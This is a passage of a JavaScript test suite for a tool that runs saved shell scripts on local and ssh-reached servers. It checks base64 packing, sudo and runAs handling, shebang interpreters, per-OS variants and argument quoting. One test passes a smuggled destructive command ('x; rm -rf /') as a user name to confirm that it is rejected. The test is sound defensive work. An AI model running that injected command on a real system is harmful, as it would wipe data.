      r = run(lineFor('echo ran\nexit 2', { mode: 'close', root: true }), { env: sudo.env });
      assert.deepStrictEqual([r.out, r.status], ['ran\n' + FINISHED(2), 2]);
      assert.deepStrictEqual(sudo.calls(), []);
      // a folder that is gone: the script does not run somewhere else
      r = run(lineFor('echo ran', { mode: 'stay', cd: path.join(dir, 'gone') }), { env: { SHELL: shell }, cwd: dir });
      assert.strictEqual(r.out, `LOGIN in ${fs.realpathSync(dir)} with -l\n`);
      assert.match(r.err, /The script was not run: its starting folder could not be opened\./);
      // without SHELL it is /bin/sh
      assert.match(e.buildPayload('true', { mode: 'stay', family: 'linux' }), /\nexec "\$\{SHELL:-\/bin\/sh\}" -l <&3 3<&-\n/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('the input of a script is the terminal again, and "close" waits for Enter there', () => {
    const p = e.buildPayload('read answer', { mode: 'close', family: 'linux' });
    assert.match(p, /\{\nread answer\n\} <&3 3<&-\n/);
    assert.match(p, /\nread scm_x <&3 3<&-\nexit "\$scm_s"\n/);
    assert.ok(!e.buildPayload('read answer', { mode: 'close', family: 'linux', tty: false }).includes('/dev/tty'));
    // The keyboard is the terminal the shell already writes to, handed on as descriptor 3, and `/dev/tty` only when the
    // error output went elsewhere: a program that waits for keys with kqueue (Claude Code, Codex) cannot do that on
    // `/dev/tty` on a Mac, and ended with "EINVAL: invalid argument, kqueue".
    const OPEN = 'if [ -t 2 ]; then exec 3<&2; else exec 3</dev/tty; fi';
    for (const mode of ['session', 'stay', 'close']) {
      for (const text of ['read answer', '#!/usr/bin/env python3\nprint(input())']) {
        for (const extra of [{}, { root: true }, { runAs: 'postgres' }]) {
          const payload = e.buildPayload(text, { mode, family: 'linux', ...extra });
          const inner = /scm_b=(\S+)/.exec(payload);
          const all = payload + (inner ? '\n' + Buffer.from(inner[1], 'base64').toString('utf8') : '');
          assert.ok(all.includes(OPEN), `${mode} ${JSON.stringify(extra)}: the terminal is opened`);
          assert.ok(!/[^3]<\/dev\/tty/.test(all.split(OPEN).join('')), `${mode} ${JSON.stringify(extra)}: nothing reads from /dev/tty itself`);
          assert.ok(all.includes(' <&3 3<&-'), 'and it is not handed on as an open descriptor');
        }
      }
    }
    assert.ok(!e.buildPayload('read answer', { mode: 'stay', family: 'linux', tty: false }).includes('<&3'));
    assert.ok(!/sudo[^\n]* -S/.test(e.buildPayload('id', { mode: 'close', family: 'linux', root: true })), 'a password is never piped to sudo');
  });

  if (has('bash')) {
    test('#!/bin/bash runs the script with bash, with its options, and the folder still carries over', () => {
      const dir = tmp();
      try {
        const text = '#!/bin/bash\na=(one two three)\necho "${#a[@]} ${a[1]} ${BASH_VERSION:+bash}"\n[[ x == x ]] && echo "it\'s ok"\nexit 6';
        let r = run(lineFor(text, { mode: 'close' }));
        assert.deepStrictEqual([r.out, r.status, r.err], ["3 two bash\nit's ok\n" + FINISHED(6), 6, '']);
        r = run(lineFor('#!/usr/bin/env bash\ncd /\necho "${BASH_VERSION:+bash}"', { mode: 'stay' }), { env: { SHELL: fakeShell(dir) } });
        assert.strictEqual(r.out, 'bash\nLOGIN in / with -l\n');
        r = run(lineFor('#!/bin/bash -e\necho one\nfalse\necho two', { mode: 'close' }));
        assert.deepStrictEqual([r.out, r.status], ['one\n' + FINISHED(1), 1], '-e from the #! line is honoured');
        r = run(lineFor('#!/no/such/dir/bash\necho "${BASH_VERSION:+bash}"'));
        assert.deepStrictEqual([r.out, r.status], ['bash\n', 0], 'a path that is not there falls back to the name');
        const sudo = fakeSudo(dir);
        r = run(lineFor('#!/bin/bash\nb=(x y)\necho "${b[1]}"', { root: true }), { env: sudo.env });
        assert.deepStrictEqual([r.out, r.status], ['y\n', 0]);
        if (!ROOT) {
          assert.deepStrictEqual(sudo.calls(), ['/bin/bash']);
        }
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    });
  }

  if (has('python3')) {
    test('#!/usr/bin/env python3 runs through a temporary file that is removed again', () => {
      const dir = tmp();
      try {
        const scratch = path.join(dir, 'tmp');
        fs.mkdirSync(scratch);
        const text = '#!/usr/bin/env python3\nimport sys\nprint("it\'s \\"py\\" $HOME é", 1 + 1)\nprint("SCM_EOF")\nsys.exit(5)';
        let r = run(lineFor(text, { mode: 'close' }), { env: { TMPDIR: scratch } });
        assert.deepStrictEqual([r.out, r.status, r.err], ['it\'s "py" $HOME é 2\nSCM_EOF\n' + FINISHED(5), 5, '']);
        assert.deepStrictEqual(fs.readdirSync(scratch), [], 'the temporary file is gone');
        // a line of the script that equals the here-document mark does not cut it short
        r = run(lineFor('#!/usr/bin/env python3\nx = """\nSCM_EOF\n"""\nprint(len(x))'), { env: { TMPDIR: scratch } });
        assert.deepStrictEqual([r.out, r.status], ['9\n', 0]);
        // as root the file is written and run by the root shell
        const sudo = fakeSudo(dir);
        r = run(lineFor('#!/usr/bin/env python3\nprint("as root")', { root: true, mode: 'close' }), { env: { ...sudo.env, TMPDIR: scratch } });
        assert.deepStrictEqual([r.out, r.status], ['as root\n' + FINISHED(0), 0]);
        assert.deepStrictEqual(fs.readdirSync(scratch), []);
        if (!ROOT) {
          assert.deepStrictEqual(sudo.calls(), ['sh']);
        }
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    });
  }

  test('a root script runs as a whole in ONE shell behind sudo: variables, pipes and redirects work', () => {
    const dir = tmp();
    try {
      const sudo = fakeSudo(dir);
      const out = path.join(dir, 'out.txt');
      const text = `v="it's one"\necho "$v" | tr a-z A-Z > '${out}'\ncat '${out}'\necho "still $v"\nexit 9`;
      const r = run(lineFor(text, { root: true, mode: 'close' }), { env: sudo.env });
      assert.deepStrictEqual([r.out, r.status, r.err], ["IT'S ONE\nstill it's one\n" + FINISHED(9), 9, '']);
      if (!ROOT) {
        assert.deepStrictEqual(sudo.calls(), ['sh'], 'sudo is called once, for a shell, and never per line');
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('runAs goes through sudo -u, starting in /', () => {
    const dir = tmp();
    try {
      const sudo = fakeSudo(dir);
      const r = run(lineFor('pwd\nw=1\necho "w=$w"', { runAs: 'postgres', root: true }), { env: sudo.env, cwd: dir });
      assert.deepStrictEqual([r.out, r.status], ['/\nw=1\n', 0]);
      assert.deepStrictEqual(sudo.calls(), ['-u postgres sh']);
      assert.throws(() => e.buildPayload('id', { mode: 'close', family: 'linux', runAs: 'x; rm -rf /' }), /not a user name/);
      // already that user: no sudo at all
      const me = os.userInfo().username;
      if (/^[A-Za-z_][A-Za-z0-9_.-]{0,31}$/.test(me)) {
        const again = fakeSudo(fs.mkdtempSync(path.join(dir, 'again-')));
        assert.strictEqual(run(lineFor('echo me', { runAs: me }), { env: again.env }).out, 'me\n');
        assert.deepStrictEqual(again.calls(), []);
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('Homebrew is never run as root, and its folders are on PATH', () => {
    const dir = tmp();
    try {
      const sudo = fakeSudo(dir);
      const r = run(lineFor('echo "$PATH"', { root: true, brew: true }), { env: sudo.env });
      assert.match(r.out, /:\/opt\/homebrew\/bin:\/usr\/local\/bin:/);
      assert.deepStrictEqual(sudo.calls(), []);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  if (!ROOT) {
    test('a server with neither sudo nor doas says so', () => {
      const dir = tmp();
      try {
        for (const tool of ['sh', 'id', 'base64']) {
          fs.symlinkSync(where(tool), path.join(dir, tool));
        }
        let r = run(lineFor('echo ran', { root: true, mode: 'close' }), { shell: '/bin/sh', env: { PATH: dir } });
        assert.deepStrictEqual([r.out, r.status], [FINISHED(1), 1]);
        assert.strictEqual(r.err.trim(), 'This needs root, and this server has neither sudo nor doas.');
        r = run(lineFor('echo ran', { runAs: 'postgres' }), { shell: '/bin/sh', env: { PATH: dir } });
        assert.deepStrictEqual([r.out, r.status], ['', 1]);
        assert.strictEqual(r.err.trim(), 'This needs to run as postgres, and this server has neither sudo nor doas.');
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    });
  }

  test('the launcher file for a remote window: a short line to type, every argument intact, and the file removes itself', () => {
    const dir = tmp();
    try {
      const bin = path.join(dir, 'bin');
      fs.mkdirSync(bin);
      const seen = path.join(dir, 'args.json');
      fs.writeFileSync(path.join(bin, 'ssh'), `#!${process.execPath}\nrequire('fs').writeFileSync(${JSON.stringify(seen)}, JSON.stringify(process.argv.slice(2)));\nprocess.stdout.write('from ssh\\n');\nprocess.exit(Number(process.env.FAKE_EXIT || 0));\n`, { mode: 0o755 });
      const env = { PATH: bin + path.delimiter + process.env.PATH };
      const cases = [
        e.sshArgs('store-web-1', "/home/me/it's my config", connectLine(NASTY, { mode: 'close', root: true }), { remoteCommandNone: true }),
        e.sshArgs('deploy@203.0.113.21', undefined, connectLine('echo 1234567\n'.repeat(400), { mode: 'stay', root: true })),
        ['-t', '--', 'store-web-1', 'a "b" $HOME `id` \\ ! % * ~ \'\' é 日本\ttab'],
      ];
      assert.ok(e.localCommandLine(cases[1]).length > 4096, 'typed whole, this line is longer than a terminal keeps');
      for (const args of cases) {
        for (const shell of SHELLS) {
          // a folder of its own, with a space in its name
          const file = path.join(fs.mkdtempSync(path.join(dir, 'scm launch-')), 'run');
          fs.writeFileSync(file, e.localLauncherFile(args), { mode: 0o600 });
          const typed = e.localShLine(file);
          assert.ok(typed.length < 300 && typed.startsWith('sh "') && !/[$`!%']/.test(typed), typed);
          fs.rmSync(seen, { force: true });
          const r = run(typed, { shell, env });
          assert.deepStrictEqual([r.out, r.status, r.err], ['from ssh\n', 0, ''], `typed into ${shell}`);
          assert.deepStrictEqual(JSON.parse(fs.readFileSync(seen, 'utf8')), args, `ssh got the arguments byte for byte (${shell})`);
          assert.strictEqual(fs.existsSync(file), false, 'the file is gone once it has started');
        }
      }
      // the file itself is read by sh, whatever it is on this computer
      for (const sh of ['dash', 'bash', 'ksh', 'zsh'].filter(has)) {
        const file = path.join(dir, `run-${sh}`);
        fs.writeFileSync(file, e.localLauncherFile(cases[0]), { mode: 0o600 });
        fs.rmSync(seen, { force: true });
        const r = cp.spawnSync(where(sh), [file], { encoding: 'utf8', env: { ...process.env, ...env, FAKE_EXIT: '7' }, timeout: 30000 });
        assert.deepStrictEqual([r.stdout, r.status], ['from ssh\n', 7], `${sh}: it ends the way ssh ends`);
        assert.deepStrictEqual(JSON.parse(fs.readFileSync(seen, 'utf8')), cases[0], sh);
        assert.strictEqual(fs.existsSync(file), false);
      }
      assert.strictEqual(e.localLauncherFile(['-t', '--', 'h', "it's"]), `rm -f -- "$0"\nexec ssh '-t' '--' 'h' 'it'\\''s'\n`);
      assert.strictEqual(e.localShLine('/tmp/scm-Ab12/run'), 'sh /tmp/scm-Ab12/run');
      assert.strictEqual(e.localShLine('C:\\Users\\me\\Temp dir\\run'), 'sh "C:\\Users\\me\\Temp dir\\run"');
      for (const bad of ['/tmp/a"b/run', '/tmp/a$b/run', '/tmp/a`b/run', '/tmp/a!b/run', '/tmp/100%/run', '/tmp/a\nb/run']) {
        assert.strictEqual(e.localShLine(bad), undefined, `${JSON.stringify(bad)} cannot be typed safely`);
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('the local command line gives ssh back exactly the arguments it was made from', () => {
    const dir = tmp();
    try {
      fs.writeFileSync(path.join(dir, 'ssh'), '#!/bin/sh\nfor a in "$@"; do printf \'%s\\n\' "$a"; done\n', { mode: 0o755 });
      const cases = [
        e.sshArgs('store-web-1', undefined, lineFor(NASTY, { mode: 'close', root: true })),
        e.sshArgs('deploy@203.0.113.21', '/home/me/My Configs/ssh (work)/config', lineFor('echo hi', { mode: 'stay' }), { remoteCommandNone: true }),
        ['-F', 'C:\\Users\\me\\.ssh\\config two', '--', 'store-db', e.windowsLine('Get-Date', 'close')],
        ['-t', '--', 'store-web-1', "it's; a | b & c > d < e (f) [g] {h} #i ~j *k ?l ^m"],
      ];
      for (const args of cases) {
        const cmd = e.localCommandLine(args);
        assert.ok(cmd, 'these can all be passed');
        for (const shell of SHELLS) {
          const r = run(cmd, { shell, env: { PATH: dir + path.delimiter + process.env.PATH } });
          assert.deepStrictEqual(r.out.split('\n').slice(0, -1), args, `arguments through ${shell}`);
        }
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
}

// ---------------------------------------------------------------- variant choice

test('every variant key has a label, and the keys cover every package manager, init system and family', () => {
  for (const key of e.VARIANT_KEYS) {
    assert.ok(e.VARIANT_LABELS[key], `label for ${key}`);
  }
  assert.deepStrictEqual(Object.keys(e.VARIANT_LABELS).sort(), [...e.VARIANT_KEYS].sort());
  for (const key of [...t.PACKAGE_MANAGERS, ...t.OS_FAMILIES].filter(k => k !== 'unknown').concat(t.INIT_KEYS, 'default')) {
    assert.ok(e.VARIANT_KEYS.includes(key), key);
  }
  assert.ok(!e.VARIANT_KEYS.includes('unknown'));
  assert.strictEqual(e.VARIANT_LABELS.apt, 'Debian / Ubuntu (apt)');
});

test('the keys are tried from the package manager down to "default"', () => {
  assert.deepStrictEqual(e.variantKeys(UBUNTU), ['apt', 'systemd', 'linux', 'default']);
  assert.deepStrictEqual(e.variantKeys(ROCKY), ['dnf', 'yum', 'systemd', 'linux', 'default']);
  assert.deepStrictEqual(e.variantKeys(CENTOS7), ['yum', 'dnf', 'systemd', 'linux', 'default']);
  assert.deepStrictEqual(e.variantKeys(ALPINE), ['apk', 'openrc', 'linux', 'default']);
  assert.deepStrictEqual(e.variantKeys(MACOS), ['brew', 'macos', 'default']);
  assert.deepStrictEqual(e.variantKeys(FREEBSD), ['pkg', 'freebsd', 'default']);
  assert.deepStrictEqual(e.variantKeys(WINDOWS), ['winget', 'windows', 'default']);
  assert.deepStrictEqual(e.variantKeys(sys('unknown', 'sunos', '', 'unknown')), ['default']);
});

test('several plain commands are one readable line; anything more than that is packed, and a packed line is known as one', () => {
  const j = e.joinPlainLines;
  assert.strictEqual(j('cd /srv/store\ngit pull --ff-only\nnpm ci --omit=dev'), 'cd /srv/store; git pull --ff-only; npm ci --omit=dev');
  assert.strictEqual(j('  uptime  \n\n\tfree -m\r\ndf -h\n'), 'uptime; free -m; df -h', 'blank lines and the space around a line do not count');
  assert.strictEqual(j('echo "a b"\necho \'c d\''), 'echo "a b"; echo \'c d\'');
  // "; " and not "&&": the next command runs whatever the one before it came to, as it does in the script
  assert.ok(!j('false\necho still here').includes('&&'));
  // one line is left as it is, and so is a long list: that is a script to read in a dialog, not on a prompt
  assert.strictEqual(j('df -h'), undefined);
  assert.strictEqual(j(Array.from({ length: 13 }, (_, i) => `echo ${i}`).join('\n')), undefined);
  // more than a plain command on some line: joining could change what it means
  for (const text of [
    'if true\nthen echo x\nfi', 'for f in a b\ndo echo $f\ndone', 'while true; do\nsleep 1\ndone', 'case $x in\na) echo a ;;\nesac',
    'f() {\necho x\n}', 'echo a \\\n  b', 'ls |\nwc -l', 'true &&\necho x', 'cat <<EOF\nx\nEOF', 'echo a # a note\necho b', '# only a note\nls',
    'echo "a\nb"', "echo 'a\nb'", 'sleep 5 &\necho x', 'echo `date`\nls', 'set -e\nls', 'exit 1\nls', 'exec bash\nls', 'trap : INT\nls', '{ echo a\necho b; }', '(cd /tmp\nls)',
  ]) {
    assert.strictEqual(j(text), undefined, JSON.stringify(text));
  }
  // typed: the joined line where the shell reads it as sh would, packed where it would not
  assert.strictEqual(e.sessionLine('cd /srv\nls -la', { family: 'linux', shell: 'bash' }), 'cd /srv; ls -la');
  assert.strictEqual(e.sessionLine('cd /srv\nls -la', { family: 'macos', shell: 'zsh' }), 'cd /srv; ls -la');
  assert.strictEqual(e.sessionLine('echo $HOME\nls', { family: 'linux', shell: 'bash' }), 'echo $HOME; ls');
  assert.ok(e.isPackedLine(e.sessionLine('echo $HOME\nls', { family: 'macos', shell: 'zsh' })), 'zsh reads $ in its own way: packed');
  assert.ok(e.isPackedLine(e.sessionLine('cd /srv\nls -la', { family: 'linux', shell: 'fish' })), 'a shell that is not sh: packed');
  assert.ok(e.isPackedLine(e.sessionLine('cd /srv\nls -la', { family: 'linux', shell: 'bash', root: true })), 'as root: one other shell runs all of it');
  // what is packed still carries the script as it was written, line by line
  const line = e.sessionLine('cd /srv\nif [ -d app ]; then ls; fi', { family: 'linux', shell: 'bash' });
  assert.ok(Buffer.from(/echo ([A-Za-z0-9+/=]+) \|/.exec(line)[1], 'base64').toString('utf8').includes('cd /srv\nif [ -d app ]; then ls; fi\n'));
  // knowing a packed line
  for (const packedOne of [line, e.runLine('ls', { family: 'linux', mode: 'close' }), e.windowsLine('Get-Date', 'session')]) {
    assert.strictEqual(e.isPackedLine(packedOne), true, packedOne.slice(0, 40));
  }
  for (const plain of ['df -h', 'cd /srv; ls -la', 'sh -c "echo hello"', 'echo aGVsbG8= | base64 -d', '']) {
    assert.strictEqual(e.isPackedLine(plain), false, plain);
  }
  // the note says the three things that matter, in plain words
  assert.match(e.PACKED_NOTE, /base64/);
  assert.match(e.PACKED_NOTE, /exactly the text shown here/);
  assert.match(e.PACKED_NOTE, /Nothing is added and nothing is hidden/);
  assert.match(e.PACKED_NOTE, /nothing runs until you press Enter/);
  assert.match(e.PACKED_NOTE, /base64 -d/);
});

test('a shell on this computer at its prompt: the plain text is typed, not the program that finds the system out', () => {
  // what `ps -A -o pid=,pgid=,tpgid=,comm=` says: the shell's own group is the one the terminal talks to, and nothing else is in it
  const others = '    1     1     0 /sbin/launchd\n  900   900   900 -zsh\n';
  assert.strictEqual(e.shellAtPrompt(others + '52863 52863 52863 /bin/zsh\n', 52863), 'zsh');
  assert.strictEqual(e.shellAtPrompt(others + '  812   812   812 -zsh\n', 812), 'zsh', 'a login shell');
  assert.strictEqual(e.shellAtPrompt('\n 4100  4100  4100 bash\n', 4100), 'bash');
  assert.strictEqual(e.shellAtPrompt(others + '52863 52863 60111 /bin/zsh\n60111 60111 60111 ssh\n', 52863), undefined, 'ssh, tmux or another program is in front');
  // a shell that was started to run something (bash -c 'ssh host', a launcher script) keeps it in its own group: that is no prompt
  assert.strictEqual(e.shellAtPrompt(others + '52863 52863 52863 bash\n52870 52863 52863 ssh\n', 52863), undefined, 'ssh shares the group of the shell');
  // a job in the background has a group of its own, and does not count
  assert.strictEqual(e.shellAtPrompt(others + '52863 52863 52863 /bin/zsh\n52900 52900 52863 sleep\n', 52863), 'zsh');
  assert.strictEqual(e.shellAtPrompt('52863 52863 0 /bin/zsh\n', 52863), undefined, 'no terminal');
  assert.strictEqual(e.shellAtPrompt('0 0 0 /bin/zsh\n', 0), undefined);
  assert.strictEqual(e.shellAtPrompt('700 700 700 /usr/bin/python3\n', 700), undefined, 'not a shell');
  assert.strictEqual(e.shellAtPrompt(others, 52863), undefined, 'the shell is not in the list');
  assert.strictEqual(e.shellAtPrompt('', 1), undefined);
  assert.strictEqual(e.shellAtPrompt('ps: no such process', 1), undefined);

  // the script of the Market that showed it: one text for Linux, one for every other system
  const net = script({ body: 'ifconfig', variants: { linux: 'ip -brief address 2>/dev/null || ip address' } });
  assert.strictEqual(e.pickedByFamily(net), true);
  assert.strictEqual(e.resolveBody(net, undefined).key, e.RUNTIME_KEY, 'not known where: the program picks there');
  const mac = { family: 'macos', distro: '', version: '', pm: 'unknown', pmSupported: false, arch: '', init: '', shell: 'zsh', platform: '' };
  const picked = e.resolveBody(net, mac);
  assert.deepStrictEqual(picked, { text: 'ifconfig', key: 'default' });
  assert.strictEqual(e.sessionLine(picked.text, { family: 'macos', shell: 'zsh' }), 'ifconfig', 'typed as it reads');
  assert.deepStrictEqual(e.resolveBody(net, { ...mac, family: 'linux', shell: 'bash' }), { text: 'ip -brief address 2>/dev/null || ip address', key: 'linux' });

  // a text for a package manager or an init system needs more than the family: there the program still picks
  assert.strictEqual(e.pickedByFamily(script({ body: 'x', variants: { apt: 'apt list' } })), false);
  assert.strictEqual(e.pickedByFamily(script({ body: 'x', variants: { systemd: 'systemctl --failed' } })), false);
  assert.strictEqual(e.pickedByFamily(script({ body: 'x', variants: { brew: 'brew list', linux: 'ls' } })), false);
  assert.strictEqual(e.pickedByFamily(script({ body: 'x' })), true);
  assert.strictEqual(e.pickedByFamily(script({ body: 'x', variants: { apt: '  ' } })), true, 'an empty text is no text');
});

test('a script gets the text for the server\'s system, or does not apply there', () => {
  const s = script({
    body: 'echo default',
    variants: { apt: 'apt list --upgradable', dnf: 'dnf check-update', apk: 'apk version -l "<"', systemd: 'systemctl --failed', openrc: 'rc-status', macos: 'softwareupdate -l', windows: 'Get-HotFix', freebsd: '   ' },
  });
  assert.deepStrictEqual(e.resolveBody(s, UBUNTU), { text: 'apt list --upgradable', key: 'apt' });
  assert.deepStrictEqual(e.resolveBody(s, ROCKY), { text: 'dnf check-update', key: 'dnf' });
  assert.deepStrictEqual(e.resolveBody(s, CENTOS7), { text: 'dnf check-update', key: 'dnf' }, 'yum falls back to the dnf text');
  assert.deepStrictEqual(e.resolveBody(script({ variants: { yum: 'yum check-update' } }), ROCKY), { text: 'yum check-update', key: 'yum' }, 'and dnf to the yum text');
  assert.deepStrictEqual(e.resolveBody(s, ALPINE), { text: 'apk version -l "<"', key: 'apk' });
  assert.deepStrictEqual(e.resolveBody(s, MACOS), { text: 'softwareupdate -l', key: 'macos' });
  assert.deepStrictEqual(e.resolveBody(s, FREEBSD), { text: 'echo default', key: 'default' }, 'an empty variant does not count');
  assert.deepStrictEqual(e.resolveBody(s, WINDOWS), { text: 'Get-HotFix', key: 'windows' });
  assert.deepStrictEqual(e.resolveBody(s, sys('linux', 'arch', 'rolling', 'pacman', 'systemd')), { text: 'systemctl --failed', key: 'systemd' });
  assert.deepStrictEqual(e.resolveBody(s, sys('linux', 'void', '', 'xbps', 'runit')), { text: 'echo default', key: 'default' });

  const linuxOnly = script({ variants: { systemd: 'systemctl --failed', openrc: 'rc-status' } });
  assert.strictEqual(e.resolveBody(linuxOnly, MACOS), undefined);
  assert.strictEqual(e.appliesTo(linuxOnly, MACOS), false);
  assert.strictEqual(e.appliesTo(linuxOnly, ALPINE), true);
  assert.strictEqual(e.appliesTo(linuxOnly, undefined), true, 'while the system is not known it may apply');
  assert.strictEqual(e.appliesTo(script({ body: 'uptime', os: ['linux', 'macos'] }), WINDOWS), false);
  assert.strictEqual(e.appliesTo(script({ body: 'uptime', os: ['linux', 'macos'] }), MACOS), true);
  assert.strictEqual(e.appliesTo(script({ body: 'uptime' }), WINDOWS), true);
  assert.strictEqual(e.appliesTo(script(), undefined), false, 'a script with no text at all applies nowhere');
  // catalogs keep the default under `variants.default`
  assert.deepStrictEqual(e.resolveBody(script({ variants: { default: 'uptime' } }), UBUNTU), { text: 'uptime', key: 'default' });

  // system not known: the body when that is all there is, else a program that picks on the server
  assert.deepStrictEqual(e.resolveBody(script({ body: 'uptime' }), undefined), { text: 'uptime', key: 'default' });
  assert.deepStrictEqual(e.resolveBody(script({ body: 'uptime', variants: { windows: 'Get-Date' } }), undefined), { text: 'uptime', key: 'default' });
  assert.strictEqual(e.resolveBody(s, undefined).key, e.RUNTIME_KEY);
  assert.strictEqual(e.resolveBody(script(), undefined), undefined);
  assert.strictEqual(e.runtimeBody(script({ body: 'uptime' })), undefined);
  assert.ok(!e.runtimeBody(s).includes('Get-HotFix'), 'PowerShell text is never put into a sh program');
});

if (POSIX) {
  test('with the system not known, the script picks its variant on the server itself', () => {
    const here = process.platform === 'darwin' ? 'macos' : process.platform === 'linux' ? 'linux' : process.platform;
    const s = script({ variants: { linux: 'echo "on linux"', macos: 'echo "on macos"', freebsd: 'echo "on freebsd"', openbsd: 'echo "on openbsd"', netbsd: 'echo "on netbsd"', windows: 'Write-Host no' } });
    let r = run(lineFor(e.runtimeBody(s)));
    assert.deepStrictEqual([r.out, r.status, r.err], [`on ${here}\n`, 0, '']);

    // the package manager comes before the family, as it does when the system is known
    const managers = ['apt-get', 'dnf', 'yum', 'zypper', 'pacman', 'apk', 'xbps-install', 'opkg'];
    const found = process.platform === 'darwin'
      ? (['brew', '/opt/homebrew/bin/brew', '/usr/local/bin/brew'].some(has) ? 'brew' : undefined)
      : process.platform === 'linux' && !fs.existsSync('/etc/NIXOS') ? managers.find(has) : undefined;
    const key = { 'apt-get': 'apt', 'xbps-install': 'xbps' }[found] ?? found;
    const all = script({ body: 'echo "picked default"', variants: Object.fromEntries(['apt', 'dnf', 'yum', 'zypper', 'pacman', 'apk', 'xbps', 'opkg', 'brew'].map(k => [k, `x=${k}\necho "picked $x" # ${k}`])) });
    r = run(lineFor(e.runtimeBody(all), { mode: 'close' }));
    if (['darwin', 'linux'].includes(process.platform)) {
      assert.deepStrictEqual([r.out, r.status], [`picked ${key ?? 'default'}\n` + FINISHED(0), 0]);
    }

    // nothing fits: it says so and fails, and the ending still shows
    r = run(lineFor(e.runtimeBody(script({ variants: { pkgin: 'echo no', nix: 'echo no' } })), { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], [FINISHED(1), 1]);
    assert.match(r.err, /^This script is not available for this system \((Darwin|Linux|\w+)\)\.\n$/);

    // every shell reads the program
    for (const shell of ['sh', 'bash', 'dash', 'zsh', 'ksh'].filter(has)) {
      const check = cp.spawnSync(shell, ['-n'], { input: e.runtimeBody(all), encoding: 'utf8' });
      assert.strictEqual(check.status, 0, `${shell} -n: ${check.stderr}`);
    }
  });

  test('the pick on the server follows the same order on other systems (uname and the package managers are stand-ins)', () => {
    const dir = tmp();
    try {
      // a PATH that holds nothing but what the transport needs, a made-up `uname` and the made-up tools of that system
      const pretend = (uname, tools) => {
        const bin = fs.mkdtempSync(path.join(dir, 'sys-'));
        for (const tool of ['sh', 'base64', 'id']) {
          fs.symlinkSync(where(tool), path.join(bin, tool));
        }
        fs.writeFileSync(path.join(bin, 'uname'), `#!/bin/sh\necho ${uname}\n`, { mode: 0o755 });
        for (const tool of tools) {
          fs.rmSync(path.join(bin, tool), { force: true });
          fs.writeFileSync(path.join(bin, tool), tool === 'id' ? '#!/bin/sh\necho 0\n' : '#!/bin/sh\n', { mode: 0o755 });
        }
        return { PATH: bin, SUDO_USER: '', DOAS_USER: '' };
      };
      const keys = ['apt', 'dnf', 'apk', 'pacman', 'pkg', 'brew', 'systemd', 'openrc', 'linux', 'freebsd'];
      const all = script({ variants: Object.fromEntries(keys.map(k => [k, `echo ${k}`])) });
      const pick = (s, env) => run(lineFor(e.runtimeBody(s)), { shell: '/bin/sh', env });
      const only = (...wanted) => script({ variants: Object.fromEntries(wanted.map(k => [k, `echo ${k}`])) });
      const init = fs.existsSync('/run/systemd/system') ? 'systemd' : 'openrc';
      if (!fs.existsSync('/etc/NIXOS')) {
        assert.strictEqual(pick(all, pretend('Linux', ['apt-get', 'dnf'])).out, 'apt\n');
        assert.strictEqual(pick(all, pretend('Linux', ['yum'])).out, 'dnf\n', 'yum falls back to the dnf text');
        assert.strictEqual(pick(only('yum', 'linux'), pretend('Linux', ['dnf'])).out, 'yum\n', 'and dnf to the yum text');
        assert.strictEqual(pick(all, pretend('Linux', ['pacman', 'apk'])).out, 'pacman\n');
        assert.strictEqual(pick(only('systemd', 'openrc', 'linux'), pretend('Linux', ['apk', 'rc-service'])).out, init + '\n', 'the init system comes before the family');
        assert.strictEqual(pick(only('freebsd', 'linux'), pretend('Linux', ['zypper'])).out, 'linux\n');
      }
      assert.strictEqual(pick(all, pretend('FreeBSD', ['pkg', 'apt-get'])).out, 'pkg\n');
      assert.strictEqual(pick(only('linux', 'freebsd'), pretend('FreeBSD', ['pkg'])).out, 'freebsd\n');
      assert.strictEqual(pick(all, pretend('Darwin', ['brew'])).out, 'brew\n');
      // Homebrew was found by its full path, so its folders are put on PATH before its text runs
      const mac = pretend('Darwin', ['brew']);
      assert.strictEqual(pick(only('brew', 'macos'), mac).out, 'brew\n');
      assert.strictEqual(pick(script({ variants: { brew: 'echo "$PATH"', macos: 'echo "$PATH"' } }), mac).out, `${mac.PATH}:/opt/homebrew/bin:/usr/local/bin:/home/linuxbrew/.linuxbrew/bin\n`);
      const branch = /\nbrew\)\n([\s\S]*?)\n;;/.exec(e.runtimeBody(only('brew', 'linux')))[1].split('\n');
      assert.deepStrictEqual(branch.slice(-3), ['PATH="$PATH:/opt/homebrew/bin:/usr/local/bin:/home/linuxbrew/.linuxbrew/bin"', 'export PATH', 'echo brew']);
      assert.ok(!/\nlinux\)\n[^;]*PATH=/.test(e.runtimeBody(only('brew', 'linux'))), 'only the Homebrew text gets them');
      // without the texts for an init system: whether systemd runs is asked of the computer the test runs on, whatever
      // `uname` is made to say, and on one that runs it (CI) the systemd text would fit
      const sunos = pick(only(...keys.filter(k => k !== 'systemd' && k !== 'openrc')), pretend('SunOS', []));
      assert.deepStrictEqual([sunos.out, sunos.status, sunos.err], ['', 1, 'This script is not available for this system (SunOS).\n']);
      assert.strictEqual(pick(script({ body: 'echo default', variants: { apt: 'echo apt' } }), pretend('SunOS', [])).out, 'default\n');
      // Homebrew behind sudo: refused before any of its text runs
      const root = pick(all, { ...pretend('Darwin', ['brew', 'id']), SUDO_USER: 'deploy' });
      assert.deepStrictEqual([root.out, root.status], ['', 1]);
      assert.match(root.err, /^Homebrew must not run as root\. Use Detect System for this server first, then run the script again\.\n$/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
}

// ---------------------------------------------------------------- placeholders

test('the {{marks}} of a script: declared ones, others, defaults, and Go templates left alone', () => {
  const s = script({
    placeholders: [
      { name: 'service', label: 'Service name', default: 'nginx', pattern: '^[A-Za-z0-9@_.:-]+$' },
      { name: 'unused', label: 'Not in the text' },
      { name: 'end', label: 'End date' },
    ],
  });
